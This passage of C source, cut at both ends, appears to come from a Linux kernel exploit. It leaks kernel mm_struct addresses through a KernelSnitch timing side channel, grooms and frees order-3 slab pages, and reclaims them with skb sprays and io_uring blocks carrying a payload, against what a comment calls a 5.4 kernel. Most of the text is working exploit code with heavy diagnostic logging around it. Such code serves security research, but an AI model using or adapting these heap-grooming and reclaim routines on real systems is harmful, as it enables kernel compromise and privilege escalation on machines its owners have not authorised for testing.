                                    fd, NULL);
      hint = 0;
      continue;
    }

    size_t index = group * batch + slot;
    if (seen[index]) {
      duplicate_slots++;
      controlled_mm_immediate_close("hint-duplicate", (size_t)attempt,
                                    fd, NULL);
      hint = 0;
      continue;
    }

    seen[index] = 1;
    counts[group]++;
    accepted_slots++;
    int close_errno = 0;
    int close_result = controlled_mm_immediate_close(
        "hint-candidate", (size_t)attempt, fd, &close_errno);
    if (close_result != 0)
      rmg_diag_checkpoint("mmcollect-hint-close-error", attempt,
                          close_errno);

    hint = counts[group] < batch ? base : 0;
    if (counts[group] == batch)
      selected = group;
  }

  size_t tracked_slots = 0;
  size_t max_group_slots = 0;
  char occupancy[224];
  size_t occupancy_len = 0;
  occupancy[0] = '\0';
  for (size_t group = 0; group < group_count; group++) {
    tracked_slots += counts[group];
    if (counts[group] > max_group_slots)
      max_group_slots = counts[group];
    size_t remaining = sizeof(occupancy) - occupancy_len;
    int written = snprintf(occupancy + occupancy_len, remaining,
                           "%s%zu:%zu", group ? "," : "", group,
                           counts[group]);
    if (written < 0 || (size_t)written >= remaining)
      break;
    occupancy_len += (size_t)written;
  }
  rmg_diag_checkpoint_text("mmcollect-hint-group-occupancy", group_count,
                           selected != CONTROLLED_RECLAIM_GROUPS,
                           occupancy);
  rmg_diag_checkpoint("mmcollect-scan-end", group_count,
                      selected != CONTROLLED_RECLAIM_GROUPS);
  mm_diag_resource_checkpoint("mmcollect-resource-after-close");

  struct mm_slabinfo slab_after = {0};
  int slab_after_ok = read_mm_slabinfo(&slab_after);
  rmg_diag_checkpoint("mmcollect-cache-after", slab_after.active_objs,
                      slab_after.num_objs);
  char summary[256];
  snprintf(summary, sizeof(summary),
           "planned=%d,attempts=%zu,candidates=%zu,accepted=%zu,"
           "duplicates=%zu,groups=%zu,slots=%zu,max_group=%zu,"
           "selected=%d,close_events=%zu,"
           "close_failures=%zu,child_timeout=%d,scan_timeout=%d,"
           "before_ok=%d,after_ok=%d",
           CONTROLLED_RECLAIM_SCAN_MAX, attempts, candidate_returns,
           accepted_slots, duplicate_slots, group_count, tracked_slots,
           max_group_slots, selected != CONTROLLED_RECLAIM_GROUPS,
           mm_diag_immediate_close_count,
           mm_diag_immediate_close_failures, child_timed_out, scan_timed_out,
           slab_before_ok, slab_after_ok);
  rmg_diag_checkpoint_text("mmcollect-hint-control-done", attempts,
                           candidate_returns, summary);
  pr_info("mmcollect hint-close result attempts=%zu candidates=%zu accepted=%zu duplicates=%zu groups=%zu slots=%zu max_group=%zu selected=%d close_events=%zu close_failures=%zu child_timeout=%d scan_timeout=%d elapsed_ms=%llu\n",
          attempts, candidate_returns, accepted_slots, duplicate_slots,
          group_count, tracked_slots, max_group_slots,
          selected != CONTROLLED_RECLAIM_GROUPS,
          mm_diag_immediate_close_count, mm_diag_immediate_close_failures,
          child_timed_out, scan_timed_out,
          (unsigned long long)(mm_diag_now_ms() - started));

  return attempts > 0 && !child_timed_out && !scan_timed_out &&
                 !mm_diag_immediate_close_failures && slab_before_ok &&
                 slab_after_ok
             ? 1
             : 0;
}
#endif
#if RMG_DIAG_CONTROLLED_MM_RETAIN_DOSE
static int run_mm_retention_dose_control(void) {
  const size_t batch = ORDER3_SIZE / MM_STRUCT_SZ;
  const size_t dose = CONTROLLED_RECLAIM_RETAIN_DOSE;
  uintptr_t bases[CONTROLLED_RECLAIM_GROUPS] = {0};
  size_t counts[CONTROLLED_RECLAIM_GROUPS] = {0};
  unsigned char seen[CONTROLLED_RECLAIM_GROUPS *
                     (ORDER3_SIZE / MM_STRUCT_SZ)] = {0};
  int held_fds[CONTROLLED_RECLAIM_RETAIN_DOSE];
  size_t group_count = 0;
  size_t target_group = CONTROLLED_RECLAIM_GROUPS;
  size_t attempts = 0;
  size_t candidates = 0;
  size_t accepted_slots = 0;
  size_t duplicate_slots = 0;
  size_t off_target_slots = 0;
  size_t retained_count = 0;
  int child_timed_out = 0;
  int scan_timed_out = 0;
  uintptr_t hint = 0;
  int cpu_count = (int)sysconf(_SC_NPROCESSORS_ONLN);
  uint64_t started = mm_diag_now_ms();
  mm_diag_immediate_close_count = 0;
  mm_diag_immediate_close_failures = 0;

  if (dose > batch) {
    rmg_diag_checkpoint("mmcollect-dose-invalid", dose, batch);
    return 0;
  }

  mm_diag_resource_checkpoint("mmcollect-resource-before");
  struct mm_slabinfo slab_before = {0};
  int slab_before_ok = read_mm_slabinfo(&slab_before);
  rmg_diag_checkpoint("mmcollect-cache-before", slab_before.active_objs,
                      slab_before.num_objs);
  rmg_diag_checkpoint("mmcollect-dose-control-start", dose,
                      CONTROLLED_RECLAIM_SCAN_MAX);
  rmg_diag_checkpoint("mmcollect-scan-start", 0, 0);

  controlled_seed_order3_pages();
  pin_to_core(0);

  for (int attempt = 1;
       attempt <= CONTROLLED_RECLAIM_SCAN_MAX && retained_count < dose;
       attempt++) {
    uint64_t elapsed = mm_diag_now_ms() - started;
    if (elapsed >= RMG_DIAG_MM_SCAN_TIMEOUT_MS) {
      scan_timed_out = 1;
      rmg_diag_checkpoint("mmcollect-scan-timeout", elapsed, attempt);
      break;
    }

    uintptr_t mm = 0;
    int fd = controlled_leak_mm(cpu_count, hint, &mm, attempt);
    attempts = (size_t)attempt;
    if (fd == -2) {
      child_timed_out = 1;
      break;
    }
    if (fd < 0)
      continue;
    candidates++;

    uintptr_t base = mm & ~(ORDER3_SIZE - 1);
    size_t slot = (mm - base) / MM_STRUCT_SZ;
    if (slot >= batch || base < DIRECT_MAP_BASE || base >= DIRECT_MAP_END) {
      controlled_mm_immediate_close("dose-invalid", (size_t)attempt, fd,
                                    NULL);
      hint = 0;
      continue;
    }

    size_t group = CONTROLLED_RECLAIM_GROUPS;
    for (size_t i = 0; i < group_count; i++) {
      if (bases[i] == base) {
        group = i;
        break;
      }
    }
    if (group == CONTROLLED_RECLAIM_GROUPS &&
        group_count < CONTROLLED_RECLAIM_GROUPS) {
      group = group_count++;
      bases[group] = base;
      if (target_group == CONTROLLED_RECLAIM_GROUPS) {
        target_group = group;
        char details[96];
        snprintf(details, sizeof(details), "base=%016zx,dose=%zu", base,
                 dose);
        rmg_diag_checkpoint_text("mmcollect-dose-target", group, attempt,
                                 details);
      }
    }
    if (group == CONTROLLED_RECLAIM_GROUPS) {
      controlled_mm_immediate_close("dose-group-limit", (size_t)attempt,
                                    fd, NULL);
      hint = 0;
      continue;
    }

    size_t index = group * batch + slot;
    if (seen[index]) {
      duplicate_slots++;
      controlled_mm_immediate_close("dose-duplicate", (size_t)attempt, fd,
                                    NULL);
      hint = 0;
      continue;
    }

    seen[index] = 1;
    counts[group]++;
    accepted_slots++;
    if (group == target_group && retained_count < dose) {
      held_fds[retained_count] = fd;
      retained_count++;
      char details[128];
      snprintf(details, sizeof(details),
               "fd=%d,base=%016zx,slot=%zu,target_slots=%zu,dose=%zu",
               fd, base, slot, retained_count, dose);
      rmg_diag_checkpoint_text("mmcollect-dose-retain", attempt,
                               retained_count, details);
    } else {
      off_target_slots++;
      controlled_mm_immediate_close("dose-off-target", (size_t)attempt,
                                    fd, NULL);
    }

#if RMG_DIAG_CONTROLLED_MM_RETAIN_SNAPSHOT_TRACE
    if (group == target_group) {
      char stage[64];
      snprintf(stage, sizeof(stage), "mmcollect-retain-step-%02zu",
               counts[group]);
      mm_diag_resource_checkpoint(stage);
    }
#endif

    hint = counts[group] < batch ? base : 0;
  }

  rmg_diag_checkpoint("mmcollect-dose-scan-end", attempts, candidates);
  mm_diag_resource_checkpoint("mmcollect-resource-dose-held");
  struct mm_slabinfo slab_held = {0};
  int slab_held_ok = read_mm_slabinfo(&slab_held);
  rmg_diag_checkpoint("mmcollect-dose-held-cache", slab_held.active_objs,
                      slab_held.num_objs);

  for (size_t i = 0; i < retained_count; i++) {
    int close_errno = 0;
    int close_result = controlled_mm_immediate_close(
        "dose-release", i + 1, held_fds[i], &close_errno);
    if (close_result != 0)
      rmg_diag_checkpoint("mmcollect-dose-close-error", i + 1,
                          close_errno);
  }

  mm_diag_resource_checkpoint("mmcollect-resource-dose-closed");
  struct mm_slabinfo slab_after = {0};
  int slab_after_ok = read_mm_slabinfo(&slab_after);
  rmg_diag_checkpoint("mmcollect-cache-after", slab_after.active_objs,
                      slab_after.num_objs);

  size_t target_slots = target_group < group_count ? counts[target_group] : 0;
  char summary[320];
  snprintf(summary, sizeof(summary),
           "planned=%d,dose=%zu,attempts=%zu,candidates=%zu,accepted=%zu,"
           "target_group=%zu,target_slots=%zu,retained=%zu,duplicates=%zu,"
           "off_target=%zu,close_events=%zu,close_failures=%zu,"
           "dose_reached=%d,child_timeout=%d,scan_timeout=%d,"
           "before_ok=%d,held_ok=%d,after_ok=%d",
           CONTROLLED_RECLAIM_SCAN_MAX, dose, attempts, candidates,
           accepted_slots, target_group, target_slots, retained_count,
           duplicate_slots, off_target_slots, mm_diag_immediate_close_count,
           mm_diag_immediate_close_failures, retained_count == dose,
           child_timed_out, scan_timed_out, slab_before_ok, slab_held_ok,
           slab_after_ok);
  rmg_diag_checkpoint_text("mmcollect-dose-control-done", attempts,
                           candidates, summary);
  pr_info("mmcollect retention-dose result dose=%zu attempts=%zu candidates=%zu accepted=%zu target_group=%zu target_slots=%zu retained=%zu duplicates=%zu off_target=%zu close_events=%zu close_failures=%zu child_timeout=%d scan_timeout=%d elapsed_ms=%llu\n",
          dose, attempts, candidates, accepted_slots, target_group,
          target_slots, retained_count, duplicate_slots, off_target_slots,
          mm_diag_immediate_close_count, mm_diag_immediate_close_failures,
          child_timed_out, scan_timed_out,
          (unsigned long long)(mm_diag_now_ms() - started));

  return retained_count == dose && !child_timed_out && !scan_timed_out &&
                 !mm_diag_immediate_close_failures && slab_before_ok &&
                 slab_held_ok && slab_after_ok
             ? 1
             : 0;
}
#endif
#endif

#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
int run_mm_collection_diagnostic(void) {
#if RMG_DIAG_CONTROLLED_MM_RETAIN_DOSE
  return run_mm_retention_dose_control();
#elif RMG_DIAG_CONTROLLED_MM_MATCH_HINTS
  return run_mm_immediate_close_hint_control();
#elif RMG_DIAG_CONTROLLED_MM_IMMEDIATE_CLOSE
  return run_mm_immediate_close_control();
#endif
  const size_t batch = ORDER3_SIZE / MM_STRUCT_SZ;
  int target_fds[ORDER3_SIZE / MM_STRUCT_SZ];
  uintptr_t base = 0;
  uintptr_t buddy_base = 0;
  int buddy_guard_fd = -1;
  uint64_t started = mm_diag_now_ms();
#if RMG_DIAG_CONTROLLED_MM_RESOURCE_TRACE
  mm_diag_resource_checkpoint("mmcollect-resource-before");
#endif
  struct mm_slabinfo slab_before = {0};
  int slab_before_ok = read_mm_slabinfo(&slab_before);
  pr_info("mmcollect cache stage=before-seed ok=%d active=%lu objects=%lu object_size=%lu objs_per_slab=%lu pages_per_slab=%lu active_slabs=%lu slabs=%lu\n",
          slab_before_ok, slab_before.active_objs, slab_before.num_objs,
          slab_before.object_size, slab_before.objects_per_slab,
          slab_before.pages_per_slab, slab_before.active_slabs,
          slab_before.num_slabs);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("mmcollect-cache-before", slab_before.active_objs,
                      slab_before.num_objs);
#endif
  for (size_t i = 0; i < batch; i++)
    target_fds[i] = -1;
  int collected = collect_controlled_mm_slab_page(
      "run-mm-collection-diagnostic", &base, target_fds, &buddy_guard_fd,
      &buddy_base);

  size_t retained = 0;
#if RMG_DIAG_CONTROLLED_MM_RESOURCE_TRACE
  for (size_t i = 0; i < batch; i++) {
    if (target_fds[i] >= 0)
      retained++;
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("mmcollect-retained-fds", retained,
                      buddy_guard_fd >= 0);
#endif
  mm_diag_resource_checkpoint("mmcollect-resource-after-scan");
  size_t close_failures = 0;
  size_t close_index = 0;
  for (size_t i = 0; i < batch; i++) {
    if (target_fds[i] >= 0) {
      int fd = target_fds[i];
      int close_result = close(fd);
      int close_errno = close_result == 0 ? 0 : errno;
      close_index++;
      if (close_result != 0)
        close_failures++;
#if RMG_DIAG_CONTROLLED_MM_CLOSE_TRACE
      mm_diag_close_progress("target", close_index, fd, close_result,
                             close_errno);
#endif
    }
  }
  if (buddy_guard_fd >= 0) {
    int fd = buddy_guard_fd;
    int close_result = close(fd);
    int close_errno = close_result == 0 ? 0 : errno;
    close_index++;
    if (close_result != 0)
      close_failures++;
#if RMG_DIAG_CONTROLLED_MM_CLOSE_TRACE
    mm_diag_close_progress("buddy", close_index, fd, close_result,
                           close_errno);
#endif
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("mmcollect-fd-close", retained, close_failures);
#endif
  mm_diag_resource_checkpoint("mmcollect-resource-after-close");
#else
  for (size_t i = 0; i < batch; i++) {
    if (target_fds[i] >= 0) {
      retained++;
      close(target_fds[i]);
    }
  }
  if (buddy_guard_fd >= 0)
    close(buddy_guard_fd);
#endif
  struct mm_slabinfo slab_after = {0};
  int slab_after_ok = read_mm_slabinfo(&slab_after);
  pr_info("mmcollect cache stage=after-close ok=%d active=%lu objects=%lu object_size=%lu objs_per_slab=%lu pages_per_slab=%lu active_slabs=%lu slabs=%lu\n",
          slab_after_ok, slab_after.active_objs, slab_after.num_objs,
          slab_after.object_size, slab_after.objects_per_slab,
          slab_after.pages_per_slab, slab_after.active_slabs,
          slab_after.num_slabs);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("mmcollect-cache-after", slab_after.active_objs,
                      slab_after.num_objs);
#endif
  pr_info("mmcollect-only result=%d base=%016zx buddy=%016zx retained=%zu/%zu guard=%d elapsed_ms=%llu\n",
          collected, base, buddy_base, retained, batch,
          buddy_guard_fd >= 0,
          (unsigned long long)(mm_diag_now_ms() - started));
  return collected;
}
#endif

int release_controlled_mm_slab_page(
    int target_fds[], int *anchor_fd_out, unsigned long *slabs_before_out) {
  const size_t batch = ORDER3_SIZE / MM_STRUCT_SZ;
  size_t trigger_count = CONTROLLED_RECLAIM_TRIGGER_SLABS * batch;
#if defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
    RMG_DIAG_CONTROLLED_RECLAIM_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("reclaim-trigger-create-start", trigger_count, batch);
#endif
  int *triggers = malloc(trigger_count * sizeof(*triggers));
  if (!triggers)
    return 0;

  pin_to_core(0);
  for (size_t i = 0; i < trigger_count; i++) {
    triggers[i] = clone_memfd();
#if defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
    RMG_DIAG_CONTROLLED_RECLAIM_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    if ((i + 1) % 64 == 0 || i + 1 == trigger_count)
      rmg_diag_checkpoint("reclaim-trigger-create", i + 1,
                          trigger_count);
#endif
  }
  int anchor_fd = clone_memfd();
#if defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
    RMG_DIAG_CONTROLLED_RECLAIM_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("reclaim-anchor-created", anchor_fd, 0);
#endif

  if (slabs_before_out) {
    struct mm_slabinfo info = {0};
    if (!read_mm_slabinfo(&info)) {
      for (size_t i = 0; i < trigger_count; i++) {
        if (triggers[i] >= 0)
          close(triggers[i]);
      }
      close(anchor_fd);
      free(triggers);
      return 0;
    }
    *slabs_before_out = info.num_slabs;
  }

  for (size_t i = 0; i + 1 < batch; i++) {
    SYSCHK(close(target_fds[i]));
    target_fds[i] = -1;
  }
#if defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
    RMG_DIAG_CONTROLLED_RECLAIM_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("reclaim-target-fds-closed", batch - 1, 0);
#endif
  usleep(1000000);
  for (size_t slab = 0; slab < CONTROLLED_RECLAIM_TRIGGER_SLABS; slab++) {
    size_t index = slab * batch;
    SYSCHK(close(triggers[index]));
    triggers[index] = -1;
#if defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
    RMG_DIAG_CONTROLLED_RECLAIM_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("reclaim-trigger-slab-closed", slab + 1,
                        CONTROLLED_RECLAIM_TRIGGER_SLABS);
#endif
  }
  SYSCHK(close(target_fds[batch - 1]));
  target_fds[batch - 1] = -1;

  size_t retained_triggers = 0;
  for (size_t i = 0; i < trigger_count; i++) {
    if (triggers[i] < 0)
      continue;
    retain_controlled_reclaim_fd(triggers[i]);
    triggers[i] = -1;
    retained_triggers++;
  }
  retain_controlled_reclaim_fd(anchor_fd);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("reclaim-trigger-fds-retained", retained_triggers,
                      controlled_reclaim_retained_fd_count);
#endif
  free(triggers);
  if (anchor_fd_out)
    *anchor_fd_out = anchor_fd;
#if defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
    RMG_DIAG_CONTROLLED_RECLAIM_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("reclaim-release-complete", anchor_fd,
                      slabs_before_out ? *slabs_before_out : 0);
#endif
  return 1;
}

static uintptr_t prepare_controlled_kernel_page(int payload_mode) {
  const size_t batch = ORDER3_SIZE / MM_STRUCT_SZ;
  int target_fds[ORDER3_SIZE / MM_STRUCT_SZ];
  uintptr_t base = 0;
  uintptr_t buddy_base = 0;
  int buddy_guard_fd = -1;

  close_reclaim_sockets();
  if (skb_buf) {
    free(skb_buf);
    skb_buf = NULL;
  }
  close_controlled_reclaim_retained_fds();
  if (!collect_controlled_mm_slab_page(
          "prepare-controlled-kernel-page", &base, target_fds,
          &buddy_guard_fd, &buddy_base)) {
    pr_warning("controlled mm group collection failed\n");
    return 0;
  }
  retain_controlled_reclaim_fd(buddy_guard_fd);
#if defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
    RMG_DIAG_CONTROLLED_RECLAIM_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("reclaim-mm-page-collected", base, buddy_base);
#endif
  pr_info("controlled reclaim optional guard fd=%d buddy=%016zx\n",
          buddy_guard_fd, buddy_base);

  skb_buf = malloc(SKB_SEND_SIZE);
  if (!skb_buf)
    return 0;
  memset(skb_buf, 0x41, SKB_SEND_SIZE);
  if (!prepare_skb_payload(base, payload_mode))
    return 0;
#if defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
    RMG_DIAG_CONTROLLED_RECLAIM_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("reclaim-skb-payload-ready", base, payload_mode);
#endif

  SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, reclaim_sv));
#if defined(RMG_DIAG_COW_SEND_TRACE) && RMG_DIAG_COW_SEND_TRACE
  int sndbuf = 16 << 20;
  errno = 0;
  int sndbuf_set_ret = setsockopt(reclaim_sv[0], SOL_SOCKET, SO_SNDBUF,
                                  &sndbuf, sizeof(sndbuf));
  int sndbuf_set_errno = sndbuf_set_ret == 0 ? 0 : errno;
  int sndbuf_actual = 0;
  socklen_t sndbuf_actual_len = sizeof(sndbuf_actual);
  errno = 0;
  int sndbuf_get_ret = getsockopt(reclaim_sv[0], SOL_SOCKET, SO_SNDBUF,
                                  &sndbuf_actual, &sndbuf_actual_len);
  int sndbuf_get_errno = sndbuf_get_ret == 0 ? 0 : errno;
  pr_info("controlled reclaim send buffer requested=%d set=%d/%d "
          "actual=%d get=%d/%d\n", sndbuf, sndbuf_set_ret,
          sndbuf_set_errno, sndbuf_actual, sndbuf_get_ret,
          sndbuf_get_errno);
#else
  int sndbuf = 8 << 20;
  setsockopt(reclaim_sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
#endif
  int flags = fcntl(reclaim_sv[0], F_GETFL, 0);
  if (flags >= 0)
    fcntl(reclaim_sv[0], F_SETFL, flags | O_NONBLOCK);
#if defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
    RMG_DIAG_CONTROLLED_RECLAIM_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("reclaim-socketpair-ready", reclaim_sv[0],
                      reclaim_sv[1]);
  rmg_diag_checkpoint("reclaim-uring-prewarm-start", 0, 0);
#endif

  struct iovec iov = {
    .iov_base = skb_buf,
    .iov_len = SKB_SEND_SIZE,
  };
  struct msghdr msg;
  memset(&msg, 0, sizeof(msg));
  msg.msg_iov = &iov;
  msg.msg_iovlen = 1;

  int uring_prewarm = controlled_uring_prewarm();
  pr_info("controlled io_uring prewarm=%d\n", uring_prewarm);
#if defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
    RMG_DIAG_CONTROLLED_RECLAIM_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("reclaim-uring-prewarm-done", uring_prewarm, 0);
#endif
  controlled_uring_finish_prewarm();
#if defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
    RMG_DIAG_CONTROLLED_RECLAIM_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("reclaim-uring-prewarm-finished", 0, 0);
  rmg_diag_checkpoint("reclaim-release-start", 0, 0);
#endif

  unsigned long slab_before = 0;
  int anchor_fd = -1;
  if (!release_controlled_mm_slab_page(
          target_fds, &anchor_fd, &slab_before))
    return 0;
#if defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
    RMG_DIAG_CONTROLLED_RECLAIM_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("reclaim-release-done", anchor_fd, slab_before);
  rmg_diag_checkpoint("reclaim-spectrum-start", 0, 0);
#endif

  /* High-order pages bypass the order-0 PCP on this 5.4 kernel and merge
   * synchronously in the buddy allocator. Map payload-backed io_uring blocks
   * at orders 3..9 before the order-3 skb fallback so a merged target is
   * captured at whichever order stopped coalescing. */
  int spectrum = controlled_spectrum_reclaim();
#if defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
    RMG_DIAG_CONTROLLED_RECLAIM_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("reclaim-spectrum-done", spectrum, 0);
  rmg_diag_checkpoint("reclaim-sendmsg-start", SKB_RECLAIM_SENDS, 0);
#endif

  int sent = 0;
#if defined(RMG_DIAG_COW_SEND_TRACE) && RMG_DIAG_COW_SEND_TRACE
  ssize_t send_results[SKB_RECLAIM_SENDS];
  int send_errnos[SKB_RECLAIM_SENDS];
  int send_attempts = 0;
  int short_sends = 0;
  int full_sends = 0;
  unsigned long long sent_bytes = 0;
#endif
  for (int i = 0; i < SKB_RECLAIM_SENDS; i++) {
#if defined(RMG_DIAG_COW_SEND_TRACE) && RMG_DIAG_COW_SEND_TRACE
    errno = 0;
    ssize_t send_ret = sendmsg(reclaim_sv[0], &msg, MSG_DONTWAIT);
    send_results[i] = send_ret;
    send_errnos[i] = send_ret < 0 ? errno : 0;
    send_attempts++;
    if (send_ret < 0)
      break;
    if (send_ret == 0)
      break;
    sent_bytes += (unsigned long long)send_ret;
    if (send_ret == (ssize_t)SKB_SEND_SIZE) {
      full_sends++;
    } else {
      short_sends++;
    }
#else
    if (sendmsg(reclaim_sv[0], &msg, MSG_DONTWAIT) <= 0)
      break;
#endif
    sent++;
#if defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
    RMG_DIAG_CONTROLLED_RECLAIM_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("reclaim-sendmsg-progress", sent,
                        SKB_RECLAIM_SENDS);
#endif
  }
  struct mm_slabinfo slab_after = {0};
  int slab_after_ok = read_mm_slabinfo(&slab_after);
  pr_info("controlled reclaim base=%016zx target_objs=%zu trigger_slabs=%d spectrum=%d sends=%d/%d anchor=%d slabs=%lu->%lu\n",
          base, batch, CONTROLLED_RECLAIM_TRIGGER_SLABS, spectrum, sent,
          SKB_RECLAIM_SENDS, anchor_fd, slab_before,
          slab_after.num_slabs);
#if defined(RMG_DIAG_COW_SEND_TRACE) && RMG_DIAG_COW_SEND_TRACE
  unsigned long long requested_bytes =
      (unsigned long long)SKB_RECLAIM_SENDS * SKB_SEND_SIZE;
  int send_stream_complete = sent == SKB_RECLAIM_SENDS &&
                             full_sends == SKB_RECLAIM_SENDS &&
                             short_sends == 0 &&
                             sent_bytes == requested_bytes;
  pr_info("controlled reclaim send summary attempts=%d positive=%d "
          "full=%d short=%d bytes=%llu requested=%llu complete=%d\n",
          send_attempts, sent, full_sends, short_sends, sent_bytes,
          requested_bytes, send_stream_complete);
  for (int i = 0; i < send_attempts; i++) {
    pr_info("controlled reclaim send[%d] ret=%zd errno=%d\n", i,
            send_results[i], send_errnos[i]);
  }
  if (!send_stream_complete) {
    pr_warning("controlled reclaim send stream incomplete; partial stream "
               "is not accepted as complete\n");
  }
#endif
#if defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
    RMG_DIAG_CONTROLLED_RECLAIM_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("reclaim-scan-result", slab_after_ok,
                      slab_after.num_slabs);
#endif
  if (!slab_after_ok || slab_after.num_slabs >= slab_before) {
    pr_warning("controlled reclaim rejected: target slab was not discarded\n");
    close_reclaim_sockets();
    return 0;
  }
  if (getenv("CONTROLLED_RECLAIM_PROBE")) {
    pr_info("controlled reclaim probe complete; skipping PI walk\n");
    close_reclaim_sockets();
    return 0;
  }
#if defined(RMG_DIAG_COW_SEND_TRACE) && RMG_DIAG_COW_SEND_TRACE
  /* A short stream is not a valid skb spray; fail closed before the readiness
   * and COW diagnostic path, even if the separate spectrum route succeeded. */
  return send_stream_complete ? base : 0;
#else
  return (spectrum || sent) ? base : 0;
#endif
}

uintptr_t prepare_kernel_page(int payload_mode) {
  if (getenv("CONTROLLED_RECLAIM"))
    return prepare_controlled_kernel_page(payload_mode);
  close_reclaim_sockets();
  mm_objs_per_slab = ORDER3_SIZE / MM_STRUCT_SZ;
  prepare_ctxs();

  skb_buf = malloc(SKB_SEND_SIZE);
  memset(skb_buf, 0x41, SKB_SEND_SIZE);

  for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
    prepare_ctx.childs[i] = clone_child();
  }
  for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
    prepare_ctx.memfds[i] = open_memfd(prepare_ctx.childs[i]);
  }

  for (size_t i = 0; i < spray_ctx.mm_cnt; i++) {
    spray_ctx.childs[i] = clone_child();
    spray_ctx.memfds[i] = open_memfd(spray_ctx.childs[i]);
  }

  int cpu_count = (int)sysconf(_SC_NPROCESSORS_ONLN);
  ks = kernelsnitch_setup(
      MM_STRUCT_SZ, MM_ORDER, cpu_count, KSNITCH_COLLISIONS, 0, 0);
#if defined(APP_PAYLOAD) && APP_PAYLOAD && \
    defined(SLIDE_KSNITCH_APPENDED_FUTEXES)
  if (payload_mode == PAGE_PAYLOAD_SLIDE) {
    kernelsnitch_set_profile(
        ks, SLIDE_KSNITCH_APPENDED_FUTEXES,
        SLIDE_KSNITCH_REPEAT_MEASUREMENT,
        SLIDE_KSNITCH_AVERAGE);
  }
#endif

  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) {
    pre_ctx.childs[i] = clone_child();
  }
  child_leak = clone_leak_child();
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) {
    post_ctx.childs[i] = clone_child();
  }

  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) {
    pre_ctx.memfds[i] = open_memfd(pre_ctx.childs[i]);
  }
  memfd_leak = open_memfd(child_leak);
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) {
    post_ctx.memfds[i] = open_memfd(post_ctx.childs[i]);
  }

  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) {
    kill_child(pre_ctx.childs[i]);
  }
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) {
    kill_child(post_ctx.childs[i]);
  }
  for (size_t i = 0; i < spray_ctx.mm_cnt; i++) {
    kill_child(spray_ctx.childs[i]);
  }
  SYSCHK(waitpid(child_leak, NULL, 0));

  if (!kernelsnitch_found_collisions(ks)) {
    pr_warning("KernelSnitch collision finding failed\n");
    kernelsnitch_cleanup(ks);
    ks = NULL;
    for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
      kill_child(prepare_ctx.childs[i]);
    }
    cleanup_page_prepare_state();
    return 0;
  }

  kernelsnitch_bruteforce(ks);
  uintptr_t leaked = ks->mm_struct;
  if (leaked == (uintptr_t)-1) {
    pr_warning("KernelSnitch mm_struct leak failed\n");
    kernelsnitch_cleanup(ks);
    ks = NULL;
    for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
      kill_child(prepare_ctx.childs[i]);
    }
    cleanup_page_prepare_state();
